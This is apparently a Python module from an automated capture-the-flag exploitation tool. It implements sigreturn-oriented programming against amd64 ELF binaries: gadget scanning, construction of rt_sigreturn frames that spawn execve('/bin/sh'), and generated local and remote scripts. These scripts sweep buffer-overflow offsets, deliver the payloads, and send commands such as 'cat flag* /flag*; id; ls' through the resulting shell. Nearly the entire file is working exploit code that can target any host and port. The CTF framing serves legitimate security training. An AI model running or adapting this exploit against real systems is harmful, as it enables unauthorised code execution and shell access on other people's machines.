"""SROP (sigreturn-oriented programming) strategy.

When an amd64 ELF exposes a ``syscall; ret`` gadget plus a way to set ``rax = 15``
(rt_sigreturn) and the vulnerability gives stack control, a single rt_sigreturn
frame suffices: the kernel restores every register from the frame, so one
``syscall`` instruction becomes execve("/bin/sh") without any pop rdi/rsi/rdx
gadgets. Frame layout follows the verified meda solve (smd_cc_challenge_pack
solutions/ctf_meda_writeup.md section 3.3): the kernel reads the ucontext at the
rsp held when the trigger ``syscall`` executes.

Honest limits (kept out of scope by the roadmap): if "/bin/sh" is not in the
image, the payload needs the string staged into a writable page first; that
write chain is not built here, the skeleton is dumped instead.
"""

from __future__ import annotations

import json
import struct
from dataclasses import dataclass, field
from pathlib import Path

from triage_web import tmpstore
from triage_web.autopwn.runner import extract_flags, run_script, target_kind
from triage_web.autopwn.strat_rop_syscall import (
    _DEFAULT_PATTERN,
    OFFSET_MAX,
    OFFSET_MIN,
    OFFSET_STEP,
    _exec_loads,
    _scan_gadgets,
)
from triage_web.autopwn.strat_smc import _phdrs

RT_SIGRETURN = 15
NR_EXECVE = 59
FRAME_SIZE = 0xF0
# uc_mcontext.gregs[0] (r8) sits at rsp+0x28 when the trigger syscall executes.
SIGCONTEXT_RSP_OFF = 0x28
# glibc REG_* ordering for uc_mcontext.gregs; each greg is 8 bytes. cs/gs/fs/ss
# are packed into the single csgsfs greg (cs@bit0, gs@bit16, fs@bit32, ss@bit48).
GREG_NAMES = (
    "r8",
    "r9",
    "r10",
    "r11",
    "r12",
    "r13",
    "r14",
    "r15",
    "rdi",
    "rsi",
    "rbp",
    "rbx",
    "rdx",
    "rax",
    "rcx",
    "rsp",
    "rip",
    "eflags",
    "csgsfs",
    "err",
    "trapno",
    "oldmask",
    "cr2",
)
FPSTATE_RSP_OFF = 0xE0  # fpstate pointer; 0 skips the FP restore
CS = 0x33
SS = 0x2B
EFLAGS = 0x202
FNAMES = ("flag.txt", "flag", "/flag", "/flag.txt")
CMDS = b"cat flag* /flag* 2>/dev/null; id; ls\n"
# rax=15 setter other than pop rax;ret. Must not contain 0f 05 (the primary
# scan would treat it as a syscall site) and 58 c3 is claimed by pop_rax first.
_RAX15_FALLBACKS = {
    "mov_rax_15": b"\x48\xc7\xc0\x0f\x00\x00\x00\xc3",  # mov rax,15; ret
}


def greg_offset(index: int) -> int:
    """rsp-relative byte offset of uc_mcontext.gregs[index] at the trigger syscall."""
    return SIGCONTEXT_RSP_OFF + 8 * index


def greg_offsets() -> dict[str, int]:
    """greg name -> rsp-relative offset, pinned by tests against the verified layout."""
    return {name: greg_offset(i) for i, name in enumerate(GREG_NAMES)}


def frame_offsets() -> dict[str, int]:
    """Every ucontext field the kernel reads, rsp-relative at the trigger syscall."""
    return {
        "uc_flags": 0x00,
        "uc_link": 0x08,
        "uc_stack.ss_sp": 0x10,
        "uc_stack.ss_flags": 0x18,
        "uc_stack.ss_size": 0x20,
        **greg_offsets(),
        "fpstate": FPSTATE_RSP_OFF,
    }


def sigreturn_frame(binsh: int, syscall_ret: int, *, rsp: int | None = None) -> bytes:
    """Build the FRAME_SIZE-byte rt_sigreturn frame.

    The frame bytes must sit at rsp when the trigger ``syscall`` executes with
    rax=15; the kernel then restores rip=syscall_ret, rdi=binsh, rax=NR_EXECVE
    (execve("/bin/sh", NULL, NULL)). rsp defaults to the /bin/sh address per the
    phase spec; execve ignores it but a sane value keeps post-failure crashes
    readable. fpstate stays 0 so no FP state is restored.
    """
    f = bytearray(FRAME_SIZE)

    def put(off: int, val: int) -> None:
        f[off : off + 8] = val.to_bytes(8, "little")

    put(greg_offset(GREG_NAMES.index("rdi")), binsh)
    put(greg_offset(GREG_NAMES.index("rax")), NR_EXECVE)
    put(greg_offset(GREG_NAMES.index("rsp")), binsh if rsp is None else rsp)
    put(greg_offset(GREG_NAMES.index("rip")), syscall_ret)
    put(greg_offset(GREG_NAMES.index("eflags")), EFLAGS)
    put(greg_offset(GREG_NAMES.index("csgsfs")), CS | (SS << 48))
    return bytes(f)


def srop_chain(offset: int, binsh: int, pop_rax: int, syscall_ret: int) -> bytes:
    """Overflow padding + [pop_rax, 15, syscall_ret] trigger + frame at trigger rsp.

    After the vulnerable return, pop rax loads 15, ret lands on syscall;ret, and
    the syscall executes with rsp pointing at the first frame byte.
    """
    frame = sigreturn_frame(binsh, syscall_ret)
    return b"A" * offset + b"".join(v.to_bytes(8, "little") for v in (pop_rax, RT_SIGRETURN, syscall_ret)) + frame


def srop_gadgets(raw: bytes) -> dict[str, int]:
    """Scan executable PT_LOADs for syscall;ret plus a rax=15 setter.

    Reuses the strat_rop_syscall gadget scan; prefers pop rax;ret and falls back
    to mov/push rax,15 setters. Empty dict when either half is missing.
    """
    gad = _scan_gadgets(raw)
    if "syscall_ret" not in gad:
        return {}
    if "pop_rax" in gad:
        return {"syscall_ret": gad["syscall_ret"], "pop_rax": gad["pop_rax"]}
    for seg in _exec_loads(_phdrs(raw)):
        data = raw[seg["offset"] : seg["offset"] + seg["filesz"]]
        for kind, pat in _RAX15_FALLBACKS.items():
            idx = data.find(pat)
            if idx != -1:
                return {"syscall_ret": gad["syscall_ret"], kind: seg["vaddr"] + idx}
    return {}


def find_binsh(raw: bytes) -> int | None:
    """vaddr of a NUL-terminated /bin/sh inside any PT_LOAD (exec or data), else None."""
    for seg in _phdrs(raw):
        if seg["type"] != 1:
            continue
        data = raw[seg["offset"] : seg["offset"] + seg["filesz"]]
        idx = data.find(b"/bin/sh\x00")
        if idx != -1:
            return seg["vaddr"] + idx
    return None


def is_pie(raw: bytes) -> bool:
    """ET_DYN (static-PIE or PIE): gadget addresses need a leaked runtime base."""
    return len(raw) >= 0x12 and struct.unpack_from("<H", raw, 0x10)[0] == 3


def srop_probe(path: str | Path) -> tuple[dict[str, int], int | None, bool] | None:
    """(gadgets, /bin/sh vaddr, PIE) for the score fn; None when unreadable or no gadget set."""
    try:
        raw = Path(path).read_bytes()
    except OSError:
        return None
    gad = srop_gadgets(raw)
    if not gad:
        return None
    return gad, find_binsh(raw), is_pie(raw)


@dataclass
class SropResult:
    ok: bool = False
    flag: str | None = None
    reason: str = ""
    log: list[str] = field(default_factory=list)
    gadgets: dict[str, int] = field(default_factory=dict)
    binsh_addr: int | None = None
    pie: bool = False
    frame_path: str = ""


def _dump_frame(meta: dict, payload: bytes, frame: bytes) -> str:
    with tmpstore.new_tempfile(prefix="srop_", suffix=".json") as fh:
        fh.write(json.dumps({**meta, "payload_hex": payload.hex(), "frame_hex": frame.hex()}, indent=1).encode())
        return fh.name


_SCRIPT_IMPORTS = "import json, os, re, subprocess, sys, tempfile, time"

_SCRIPT_BODY = """
def p64(v):
    return v.to_bytes(8, "little")


def attempt(payload, cmds):
    proc = subprocess.Popen(
        [EXE],
        stdin=subprocess.PIPE,
        stdout=open(OUT, "wb"),
        stderr=subprocess.STDOUT,
        cwd=WORK,
    )
    try:
        time.sleep(0.3)
        try:
            proc.stdin.write(payload)
            proc.stdin.flush()
        except OSError:
            pass
        time.sleep(0.3)
        try:
            proc.stdin.write(cmds)
            proc.stdin.flush()
            proc.stdin.close()
        except OSError:
            pass
        try:
            proc.wait(timeout=3.0)
        except subprocess.TimeoutExpired:
            pass
        try:
            proc.kill()
        except OSError:
            pass
        proc.wait()
        with open(OUT, "rb") as fh:
            return fh.read()
    finally:
        try:
            proc.kill()
        except OSError:
            pass


def run_all():
    if not os.access(EXE, os.X_OK):
        try:
            os.chmod(EXE, 0o755)
        except OSError:
            pass
    for off in OFFSETS:
        if time.monotonic() > DEADLINE:
            return None
        payload = b"A" * off + b"".join(p64(v) for v in TRIGGER) + FRAME
        out = attempt(payload, CMDS)
        text = out.decode("utf-8", "replace")
        if text:
            sys.stdout.write(text)
            sys.stdout.flush()
        hit = re.search(PATTERN, text)
        if hit:
            return {"offset": off, "flag": hit.group(0)}
    return None


hit = run_all()
if hit:
    sys.stdout.write("SROP-HIT " + json.dumps(hit) + "\\n")
else:
    sys.stdout.write("SROP-MISS\\n")
"""


def _build_script(exe: str, work: str, pattern: str, trigger: tuple[int, int, int], frame: bytes, budget: float) -> str:
    head = [
        _SCRIPT_IMPORTS,
        f"EXE = {exe!r}",
        f"WORK = {work!r}",
        f"PATTERN = {pattern!r}",
        f"TRIGGER = {list(trigger)!r}",
        f"FRAME = bytes.fromhex({frame.hex()!r})",
        f"CMDS = {CMDS!r}",
        f"OFFSETS = {list(range(OFFSET_MIN, OFFSET_MAX + 1, OFFSET_STEP))!r}",
        "OUT = tempfile.NamedTemporaryFile(prefix='sropout_', suffix='.bin', delete=False).name",
        f"DEADLINE = time.monotonic() + {max(5.0, budget - 10.0):.1f}",
    ]
    return "\n".join(head) + "\n" + _SCRIPT_BODY


_REMOTE_SCRIPT = r"""
import json, re, socket, sys, time

HOST = %(host)r
PORT = %(port)d
PATTERN = %(pattern)r
PAYLOADS = json.load(open(%(payloads_file)s, encoding="utf-8"))
CMDS = %(cmds)r
DEADLINE = time.monotonic() + %(budget).1f

found = None
idx = -1
for idx, entry in enumerate(PAYLOADS):
    if found or time.monotonic() > DEADLINE:
        break
    try:
        with socket.create_connection((HOST, PORT), timeout=min(10.0, max(3.0, DEADLINE - time.monotonic()))) as s:
            s.settimeout(max(3.0, min(10.0, DEADLINE - time.monotonic())))
            s.sendall(bytes.fromhex(entry["payload_hex"]))
            time.sleep(0.3)
            s.sendall(CMDS)
            try:
                s.shutdown(socket.SHUT_WR)
            except OSError:
                pass
            chunks = []
            try:
                while True:
                    chunk = s.recv(65536)
                    if not chunk:
                        break
                    chunks.append(chunk)
            except (TimeoutError, socket.timeout):
                pass
            out = b"".join(chunks)
    except OSError as exc:
        print("SROP-ERR " + repr(exc), flush=True)
        continue
    m = re.search(PATTERN, out.decode("utf-8", "replace"))
    if m:
        found = m.group(0)
        break

if found:
    sys.stdout.write("SROP-FLAG " + found + "\n")
    sys.stdout.write("SROP-IDX " + str(idx) + "\n")
else:
    sys.stdout.write("SROP-MISS\n")
"""


def _build_remote_script(host: str, port: int, pattern: str, payloads_file: str, budget: float) -> str:
    return _REMOTE_SCRIPT % {
        "host": host,
        "port": port,
        "pattern": pattern,
        "payloads_file": repr(payloads_file),
        "budget": budget,
        "cmds": repr(CMDS),
    }


def _needs_sweep_retry(out: bytes, proc) -> bool:
    """True when the sweep crashed before printing any SROP marker: no
    parseable verdict at all (not even SROP-MISS) can be a transient spawn or
    IO failure. A printed marker is the verdict - deterministic, never
    retried; unrunnable or timed-out runs are not either."""
    text = out.decode("utf-8", "replace")
    if "SROP-MISS" in text or "SROP-HIT" in text or "SROP-FLAG" in text:
        return False
    return proc.runnable and not proc.timed_out


def solve_srop(
    path: str,
    *,
    flag_pattern: str | None = None,
    remote: tuple[str, int] | None = None,
    server_cmd: str | None = None,
    timeout: float = 90.0,
) -> SropResult:
    res = SropResult()
    if target_kind(path) != "elf":
        res.reason = "not an ELF target"
        return res
    try:
        raw = Path(path).read_bytes()
    except OSError as exc:
        res.reason = f"unreadable target: {exc}"
        return res
    if raw[:4] != b"\x7fELF" or raw[4] != 2:
        res.reason = "not a 64-bit ELF"
        return res
    e_machine = struct.unpack_from("<H", raw, 0x12)[0]
    if e_machine != 62:
        res.reason = f"unsupported machine for SROP: e_machine={e_machine}"
        return res
    if not _exec_loads(_phdrs(raw)):
        res.reason = "no executable segment"
        return res
    res.gadgets = srop_gadgets(raw)
    res.pie = is_pie(raw)
    res.binsh_addr = find_binsh(raw)
    res.log.append("gadgets: " + ", ".join(f"{k}@{v:#x}" for k, v in sorted(res.gadgets.items(), key=lambda kv: kv[1])))
    res.log.append(f"pie={res.pie} binsh={res.binsh_addr if res.binsh_addr is None else hex(res.binsh_addr)}")
    if "syscall_ret" not in res.gadgets:
        res.reason = "no syscall;ret gadget in the executable segments"
        return res
    rax15 = [k for k in ("pop_rax", "mov_rax_15") if k in res.gadgets]
    if not rax15:
        res.reason = "no rax=15 setter: need pop rax;ret (or a mov rax,15;ret equivalent)"
        return res
    pop_rax = res.gadgets[rax15[0]]
    syscall_ret = res.gadgets["syscall_ret"]
    trigger = (pop_rax, RT_SIGRETURN, syscall_ret)
    pattern = flag_pattern or _DEFAULT_PATTERN

    if res.binsh_addr is None:
        # Honest degradation: execve(NULL) cannot succeed, so dump the skeleton
        # (full recon) instead of running a doomed chain.
        frame = sigreturn_frame(0, syscall_ret)
        payload = b"A" * OFFSET_MIN + b"".join(v.to_bytes(8, "little") for v in trigger) + frame
        res.frame_path = _dump_frame(
            {
                "note": (
                    "skeleton only: /bin/sh is not in the image; stage it into a writable page "
                    "first (write chain not built in this phase)"
                ),
                "gadgets": res.gadgets,
                "binsh_addr": None,
                "pie": res.pie,
                "offset": OFFSET_MIN,
            },
            payload,
            frame,
        )
        res.reason = (
            "/bin/sh not present in the image; stage it into a writable page first "
            "(write chain not built in this phase)"
        )
        return res

    frame = sigreturn_frame(res.binsh_addr, syscall_ret)
    payloads = [
        {"offset": off, "payload_hex": srop_chain(off, res.binsh_addr, pop_rax, syscall_ret).hex()}
        for off in range(OFFSET_MIN, OFFSET_MAX + 1, OFFSET_STEP)
    ]

    if remote is not None:
        host, port = remote
        script = ""
        with tmpstore.new_tempfile(prefix="srop_payloads_", suffix=".json") as fh:
            fh.write(json.dumps(payloads).encode())
            script = _build_remote_script(host, port, pattern, str(fh.name), timeout)
            proc = run_script(
                script,
                net="full" if not server_cmd else True,
                server_cmd=server_cmd,
                server_port=port if server_cmd else None,
                timeout=timeout,
            )
            out = proc.stdout + proc.stderr
            if _needs_sweep_retry(out, proc):
                res.log.append("sweep output carried no SROP marker; one retry with the same script")
                proc = run_script(
                    script,
                    net="full" if not server_cmd else True,
                    server_cmd=server_cmd,
                    server_port=port if server_cmd else None,
                    timeout=timeout,
                )
        out = proc.stdout + proc.stderr
        flags = extract_flags(out, flag_pattern)
        if flags:
            res.ok = True
            res.flag = flags[0]
            idx = 0
            for ln in out.decode("utf-8", "replace").splitlines():
                if ln.startswith("SROP-IDX "):
                    idx = int(ln.split()[1])
            chosen = payloads[min(idx, len(payloads) - 1)]
            res.frame_path = _dump_frame(
                {
                    "gadgets": res.gadgets,
                    "binsh_addr": res.binsh_addr,
                    "pie": res.pie,
                    "offset": chosen["offset"],
                    "remote": f"{host}:{port}" + (" (local sim)" if server_cmd else ""),
                },
                bytes.fromhex(chosen["payload_hex"]),
                frame,
            )
            return res
        tail = out.decode("utf-8", "replace")[-300:]
        res.reason = f"remote: exhausted offsets with no flag; output tail: {tail!r}"
        return res

    staged_dir = None
    try:
        from triage_web.autopwn.runner import stage_dummy_flag

        if not any((Path(path).parent / n).exists() for n in FNAMES):
            staged_dir = stage_dummy_flag(path, force=True)
            if staged_dir is not None:
                path = str(staged_dir / Path(path).name)
        exe = str(path)
        work = str(Path(path).resolve().parent)
        script = _build_script(exe, work, pattern, trigger, frame, timeout)
        proc = run_script(script, timeout=timeout)
        out = proc.stdout + proc.stderr
        if _needs_sweep_retry(out, proc):
            res.log.append("sweep output carried no SROP marker; one retry with the same script")
            proc = run_script(script, timeout=timeout)
    finally:
        if staged_dir is not None:
            from triage_web import tmpstore as _ts

            _ts.discard(staged_dir)
    out = proc.stdout + proc.stderr
    flags = extract_flags(out, flag_pattern)
    hits = [ln for ln in out.decode("utf-8", "replace").splitlines() if ln.startswith("SROP-HIT ")]
    if flags:
        res.ok = True
        res.flag = flags[0]
        meta: dict = {"gadgets": res.gadgets, "binsh_addr": res.binsh_addr, "pie": res.pie, "offset": OFFSET_MIN}
        if hits:
            meta.update(json.loads(hits[-1][9:]))
        res.frame_path = _dump_frame(
            meta,
            srop_chain(meta.get("offset", OFFSET_MIN), res.binsh_addr, pop_rax, syscall_ret),
            frame,
        )
        return res
    tail = out.decode("utf-8", "replace")[-300:]
    if proc.timed_out:
        res.reason = f"local solve timed out after {timeout:.0f}s; output tail: {tail!r}"
    elif not proc.runnable:
        res.reason = f"solver script could not run: {proc.text[:200]}"
    else:
        res.reason = f"exhausted offsets locally with no flag; output tail: {tail!r}"
    return res
